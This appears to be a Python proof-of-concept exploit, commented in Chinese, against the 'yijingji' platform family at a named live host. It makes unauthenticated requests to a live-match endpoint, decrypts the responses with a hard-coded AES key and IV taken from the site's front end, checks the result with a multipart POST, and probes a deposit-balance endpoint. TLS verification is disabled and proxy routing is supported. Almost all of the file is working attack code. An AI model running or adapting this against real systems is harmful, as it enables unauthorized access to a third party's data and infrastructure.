#!/usr/bin/env python3
# yijingji 系 /Apis/Live/getLiveList 免签名未授权读取实时赛事数据
# 用法: python3 yijingji_live_getlivelist_unauth.py https://www.yijingji.club:9758 [--proxy http://IP:PORT]
# 依赖: pip install pycryptodome requests
import base64, json, sys, argparse

try:
    from Crypto.Cipher import AES
except ImportError:
    sys.exit("pip install pycryptodome")

import requests

# 响应体 AES 参数（取自该系前端产物，目标同族通用；以目标实际前端解出的为准）
AES_KEY = b"s8k2f7d9a5q4w6e8r3t1y5u7i0p9l2k4"   # 32B -> AES-256
AES_IV  = b"9x2m7k5n8p4q6r3t"                  # 16B

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


def dec(body: bytes) -> str:
    raw = base64.b64decode(body, validate=False)
    pt = AES.new(AES_KEY, AES.MODE_CBC, AES_IV).decrypt(raw)
    return pt.rstrip(b"\x00").decode("utf-8", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("target", help="https://host:port")
    ap.add_argument("--proxy", default=None)
    a = ap.parse_args()
    base = a.target.rstrip("/")
    s = requests.Session()
    s.trust_env = False          # 不走系统代理，需要时用 --proxy 显式指定
    if a.proxy:
        s.proxies = {"http": a.proxy, "https": a.proxy}
    s.headers.update({"User-Agent": UA})

    url = base + "/Apis/Live/getLiveList"

    print("[*] step1 GET 裸请求（无 Cookie/无签名/无 body）")
    r = s.get(url, verify=False, timeout=30)
    print("    ->", r.status_code, len(r.content), "bytes")
    if len(r.content) < 400 and b"Key" in r.content:
        print("    [-] 被 Key 门拦截：", r.content[:200])
        return
    print("[+] step1 命中，status:1 判定随后按解密结果给出")

    try:
        txt = dec(r.content)
    except Exception as e:
        print("    [!] 解密失败(可能 key/iv 不同)：", e)
        txt = r.text
    print("[*] 解密明文前 400 字：", txt[:400])

    try:
        j = json.loads(txt)
    except Exception:
        print("[!] 非 JSON，需人工确认")
        return
    print("[*] status =", j.get("status"), " data 条数 =", len(j.get("data") or []))
    if j.get("data"):
        d0 = j["data"][0]
        print("[*] data[0] 关键字段：",
              {k: d0.get(k) for k in
               ("match_id", "tournament_name", "home_team_name", "away_team_name",
                "home_score", "away_score", "match_time", "status_id")})
        print("[*] data[0].url =", d0.get("url"))

    print("[*] step2 multipart 形态复核")
    files = {"_": (None, "1")}
    r2 = s.post(url, files=files, verify=False, timeout=30)
    print("    ->", r2.status_code, len(r2.content), "bytes",
          "status=", json.loads(dec(r2.content)).get("status", "?") if r2.ok else "?")

    print("[*] step3 阴性对照 Deposit/getUserMoney（应 1005）")
    r3 = s.post(base + "/Apis/Deposit/getUserMoney",
                data={}, headers={"Content-Type": "application/x-www-form-urlencoded"},
                verify=False, timeout=30)
    print("    ->", r3.status_code, len(r3.content), "bytes:", r3.text[:200])


if __name__ == "__main__":
    import urllib3; urllib3.disable_warnings()
    main()